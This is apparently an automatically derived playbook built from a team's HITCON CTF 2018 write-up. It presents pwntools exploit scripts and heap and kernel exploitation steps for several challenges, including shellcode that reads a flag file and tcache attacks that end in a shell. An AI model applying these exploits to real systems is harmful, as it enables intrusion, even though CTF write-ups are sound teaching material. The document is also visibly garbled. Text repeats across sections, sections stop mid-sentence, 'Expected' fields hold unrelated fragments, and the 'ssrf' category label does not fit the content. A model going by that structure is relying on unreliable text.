# HITCON CTF 2018 Write up

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DAD0BA433F8A93AE`
> Repository: balsn/ctf_writeup
> Original path: 20181019-hitconctf/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181019-hitconctf/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 20181019 Hitconctf
**Difficulty:** 

## Description

NX disable. swap function doesn't check the index, and the machine == stack[-1].

## Concept

NX disable. swap function doesn't check the index, and the machine == stack[-1].

## Objective

Reproduce the documented solution for HITCON CTF 2018 Write up and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Abyss I
- Abyss I (command 2)
- Abyss I (command 3)
- Abyss II

## Tools

curl, netcat, python, pwntools, gdb, file, tshark, hashcat, radare2, gmpy2, pycryptodome

## Phases

### analysis: Abyss I

NX disable. swap function doesn't check the index, and the machine == stack[-1].

Documented artifact:
void swap_()
{
  unsigned int tmp;

  tmp = stack[machine - 1];
  stack[machine - 1] = stack[machine - 2];
  stack[machine - 2] = tmp;
}

### analysis: Abyss I (command 2)

NX disable. swap function doesn't check the index, and the machine == stack[-1].

```python
p = '31' + 'a' + op['minus']         # -31
p += op['swap']                      # stack point to write.got
p += 'a' + op['store']               # store the high 4 byte
p += str( 2107662 + 70 ) + op['add'] # add offset -> write.got point to our input
p += 'a' + op['fetch']               # recover high 4 byte
p += op['write'],                    # write() to jmp to our shellcode
```

### analysis: Abyss I (command 3)

NX disable. swap function doesn't check the index, and the machine == stack[-1].

```python
#!/usr/bin/env python
from pwn import *

# <REDACTED_FLAG>
# <REDACTED_FLAG>

context.arch = 'amd64'
host , port = '{target_ip}' , 31733
y = remote( host , port )

kernel = open( './kernel.bin' ).read()

s = '31a-\\a:2107732+a;,' + '\x90' * 70
s += asm(
    shellcraft.pushstr( 'flag\x00' ) + 
    shellcraft.open( 'rsp' , 0 , 0 ) +
    shellcraft.read( 'rax' , 'rsp' , 0x70 ) +
    shellcraft.write( 1 , 'rsp' , 0x70 )
)

y.sendlineafter( 'down.' , s )

y.interactive()
```

### analysis: Abyss II

Part of code of hypercall read handler in Hypervisor: Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but kmalloc will still return 0 in the end. ret = malloc_top(nb); if ( ret ) return ret; } return 0; } We can not use the condition 1, because if we wa

```c
rw((unsigned int)fd_map[fd].real_fd, *(_QWORD *)&vm->mem + buf, len);
```

**Expected:** return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top.

### analysis: Abyss II (command 2)

Part of code of hypercall read handler in Hypervisor: Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but kmalloc will still return 0 in the end. ret = malloc_top(nb); if ( ret ) return ret; } return 0; } We can not use the condition 1, because if we wa

Documented artifact:
vaddr = *(_DWORD *)(vm->run + *(_QWORD *)(vm->run + 40LL));
if ( (unsigned __int64)vaddr >= vm->mem_size )
     __assert_fail("0 mem_size", "hypercall.c", 0x7Eu, "handle_rw");
arg = (_QWORD *)(*(_QWORD *)&vm->mem + vaddr);
fd = *arg;
buf = arg[1];
len = arg[2];
MAY_INIT_FD_MAP();
if ( fd >= 0 && fd = vm->mem_size )
        __assert_fail("0 mem_size", "hypercall.c", 0x83u, "handle_rw");
    read_ret = rw((unsigned int)fd_map[fd].real_fd, *(_QWORD *)&vm->mem + buf, len);
    if ( read_ret < 0 )
        read_ret = -*__errno_location();
}
else
{
    read_ret = -9;
}

**Expected:** return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top.

### analysis: Abyss II (command 3)

Part of code of hypercall read handler in Hypervisor: Hypercall read handler: Kernel kmalloc(): len > 0xffffffff: if ( len > 0xFFFFFFFF ) return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top. ret = malloc_top(nb); if ( ret ) return ret; If malloc_top return 0, it won't return 0 directly, but kmalloc will still return 0 in the end. ret = malloc_top(nb); if ( ret ) return ret; } return 0; } We can not use the condition 1, because if we wa

```c
signed __int64 __usercall sys_read@(__int64 size_@, int fd_@, unsigned __int64 buf@)
{
  signed __int64 ret; // rbx
  __int64 l; // r12
  void *vbuf; // rbp
  _QWORD *dst; // r13
  __int64 paddr; // rsi
  __int64 v8; // rcx

  ret = -9i64;
  if ( fd_ >= 0 )
  {
    l = size_;
    vbuf = (void *)buf;
    ret = -14i64;
    if ( (unsigned int)access_ok(size_, 1, buf) )
    {
      dst = (_QWORD *)kmalloc(l, 0);
      paddr = physical((signed __int64)dst);
      ret = (signed int)hyper_read(l, v8, fd_, paddr);
      if ( ret >= 0 )
        qmemcpy(vbuf, dst, ret);
      kfree(dst);
    }
  }
  return ret;
}

__int64 __usercall hyper_read@(__int64 len@, __int64 a2@, int fd@, __int64 buf@)
{
  __int64 l; // r12
  _QWORD *vaddr; // rax
  _QWORD *v; // rbx
  unsigned int paddr; // eax
  unsigned int v8; // ST0C_4

  l = len;
  vaddr = (_QWORD *)kmalloc(0x18ui64, 0);
  *vaddr = fd;
  vaddr[1] = buf;
  vaddr[2] = l;
  v = vaddr;
  paddr = physical((signed __int64)vaddr);
  vmmcall(0x8001u, paddr);
  kfree(v);
  return v8;
}
```

**Expected:** return 0i64; if kmalloc doesnt find the appropriate chunk in sorted bin, it will allocate from top by malloc_top.

### analysis: Baby Tcache

Off-by-one null byte on heap. Overwrite next chunck inuse bit and set proper pre_size. Free next chunck and it will merge to previous chunck. At this point, there is a overlap large unsorted bin. Free one 0x20 chunck and malloc property size. Let unsorted bin fd overwrite tcache fd. Partially ovewrite last two bytes to tcache fd point to _IO_2_1_stdout_. Then, you can malloc a address at _IO_2_1_stdout_. Properly modify the value of _IO_2_1_stdout_. Set _flag = 0x800 Overwrite last byte of write

Documented artifact:
Beacause we don't know libc address, we partially ovewrite last byte of _IO_read_base.
Thanks to off-by-one, I can overwrite last byte of _IO_write_base to zero.
Next time call puts. It will print from _IO_write_base and leak libc address.

Malloc 0x100, there are two heap with same address.
Double free the same address and modify the fd to `__free_hook`.
Modify `__free_hook` value to `one_gadget` and get shell.

**Expected:** sub_4011D0

### analysis: Baby Tcache (command 2)

Off-by-one null byte on heap. Overwrite next chunck inuse bit and set proper pre_size. Free next chunck and it will merge to previous chunck. At this point, there is a overlap large unsorted bin. Free one 0x20 chunck and malloc property size. Let unsorted bin fd overwrite tcache fd. Partially ovewrite last two bytes to tcache fd point to _IO_2_1_stdout_. Then, you can malloc a address at _IO_2_1_stdout_. Properly modify the value of _IO_2_1_stdout_. Set _flag = 0x800 Overwrite last byte of write

Documented artifact:
### Children Tcache
strcpy will cause off-one-byte null byte.
Beacause of the null terminating, we can't set pre_size and inuse bit at same time.
So we first set inuse bit of the next chunck.
Repeat free and malloc to fix pre_size to the correct value.
Free next chunck and get a overlapping unsorted bin.
Malloc a proper size to let unsorted bin fd overwrite to one heap content.
Call `Show heap` to leak libc address.

Malloc 0x30, there are two heap with same address.
Double free the same address and modify the fd to `__free_hook`.
Modify `__free_hook` value to `one_gadget` and get shell.

**Expected:** sub_4011D0

### analysis: Baby Tcache (command 3)

Off-by-one null byte on heap. Overwrite next chunck inuse bit and set proper pre_size. Free next chunck and it will merge to previous chunck. At this point, there is a overlap large unsorted bin. Free one 0x20 chunck and malloc property size. Let unsorted bin fd overwrite tcache fd. Partially ovewrite last two bytes to tcache fd point to _IO_2_1_stdout_. Then, you can malloc a address at _IO_2_1_stdout_. Properly modify the value of _IO_2_1_stdout_. Set _flag = 0x800 Overwrite last byte of write

Documented artifact:
### tftp
There is a format string vulnerability when mode is unknown.
Beacuse syslog take second parameter as a format string.
Now we have a arbitrarily write.

**Expected:** sub_4011D0

### analysis: Code

Perform the documented Code step.

**Expected:** #!/usr/bin/env python2

from pwn import *
from IPython import embed
from Crypto.Cipher import AES
import pickle

context.arch = 'amd64'

r = remote('{target_ip}', 21700)

def add(idx, typ, sz, data):
    r.sendlineafter('exit', '1')
    r.sendlineafter('index:', str(idx))
    r.sendlineafter('type:', str(typ))
    r.sendlineafter('size:', str(sz))
    r.sendafter('Note:', data)

def show(idx):
    r.sendlineafter('exit', '2')
    r.sendlineafter('index:', str(idx))
    return r.recvline()

def delete(idx):
    r.sendlineafter('exit', '3')
    r.sendlineafter('index:', str(idx))

add(2, 1, 0x11, '\x00'*0x11)
x = show(2)
blocks = [0]*4
for i in range(2):
    blocks[i] = int(x[32*i:32*(i+1)], 16)
    #print '%x' % blocks[i]

# leak iv
#key = '1111111111111111'
key = '$#@!zxcvasdfqwer'
iv = ('%032x' % blocks[0]).decode('hex')
aes_iv = AES.new(key, AES.MODE_CBC, '\x00'*16)
iv = aes_iv.decrypt(iv)
print 'iv:', iv.encode('hex')

def ciphertext2plain(cipher):
    global key, iv
    last = c

### analysis: EL0

Observation First, we have bios.bin. bios.bin can be divided into several parts which contain the codes of different levels. You can find an ELF binary appended to bios.bin. Then you can reverse it. The binary contains the code of EL0 level. exploit 1. There is a print_flag function at 0x400104. 2. Customized scanf with gets can trigger overflow. 3. Just overwrite the function pointer and print flag. from pwn import * r=remote("{target_ip}",6666) r.recvuntil("cmd> ") r.sendline("0") r.recvunti

Documented artifact:
#### EL1

##### Observation

In gdb, if you step in svc instruction, you'll get into supervisor level which is EL1 level.

The code base is 0xffffffffc0000000. And you can find the code of EL1 level in bios.bin at 0xB0000

##### exploit

1. There is also a print_flag function in EL1 level. It's located at 0xffffffffc0008408.
2. You can leverage mprotect to make good use of shellcode.
3. Fortunately, there is no ASLR. We can find out that the return address of the function that handles syscall is stored at a fixed address which is 0xffffffffc0019bb9
4. Trigger read like this, `read(0,0xffffffffc0019bb8,1)`, can overwrite the return address then control the control flow in EL1 level.
5. However, we can only overwrite one byte. The original return address is 0xffffffffc000a830. We cannot change it to 0xffffffffc0008408.
6. After a while, I found an useful gadget at 0xffffffffc0008f30 which will return again. And the return address is located at 0xffffffffc0019c08.
7.

**Expected:** 2. Get the useful data
...
3. Sort with some order
...
4. The last two char is the hex of flag
...
### EV3 Scanner

1. Get the data from pklg
...
8. Reverse the even line, and replace some useless link and symbol.
...
[keystone](http://www.keystone-engine.org/) to assemble

[capstone](http://www.capstone-engine.org/) to disassemble

[unicorn](https://www.unicorn-engine.org/) to emulate

also the mighty **pwntools** which can do everything

[riscv-tools](https://github.com/riscv/riscv-tools) for risc-v architecture ( compile this need lots of time, remember to set multithread flag `-j8` )

[wabt](https://github.com/WebAssembly/wabt) for wasm architecture

#### assemble

For assemble, we need to **assemble** assembly code to machine code

**pwntools** is enough for most architecture

However, pwntools `asm` for **mips** didn't get the right answer. Use keystone instead

#### disassemble

For disassemble, we need to **disassemble** machine code to assembly code

At first, I also use **pwntools** for disassemble, and use regex replace to fix the format

Then, one of my teammate realize that the server use **capstone** to do disassemble

#### emulate

For emulate, the server will give u

### analysis: EL0 (command 2)

Observation First, we have bios.bin. bios.bin can be divided into several parts which contain the codes of different levels. You can find an ELF binary appended to bios.bin. Then you can reverse it. The binary contains the code of EL0 level. exploit 1. There is a print_flag function at 0x400104. 2. Customized scanf with gets can trigger overflow. 3. Just overwrite the function pointer and print flag. from pwn import * r=remote("{target_ip}",6666) r.recvuntil("cmd> ") r.sendline("0") r.recvunti

Documented artifact:
## Misc

### EV3 Basic
1. Extract the data from pklg

**Expected:** 2. Get the useful data
...
3. Sort with some order
...
4. The last two char is the hex of flag
...
### EV3 Scanner

1. Get the data from pklg
...
8. Reverse the even line, and replace some useless link and symbol.
...
[keystone](http://www.keystone-engine.org/) to assemble

[capstone](http://www.capstone-engine.org/) to disassemble

[unicorn](https://www.unicorn-engine.org/) to emulate

also the mighty **pwntools** which can do everything

[riscv-tools](https://github.com/riscv/riscv-tools) for risc-v architecture ( compile this need lots of time, remember to set multithread flag `-j8` )

[wabt](https://github.com/WebAssembly/wabt) for wasm architecture

#### assemble

For assemble, we need to **assemble** assembly code to machine code

**pwntools** is enough for most architecture

However, pwntools `asm` for **mips** didn't get the right answer. Use keystone instead

#### disassemble

For disassemble, we need to **disassemble** machine code to assembly code

At first, I also use **pwntools** for disassemble, and use regex replace to fix the format

Then, one of my teammate realize that the server use **capstone** to do disassemble

#### emulate

For emulate, the server will give u

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20181019-hitconctf/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20181019-hitconctf/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
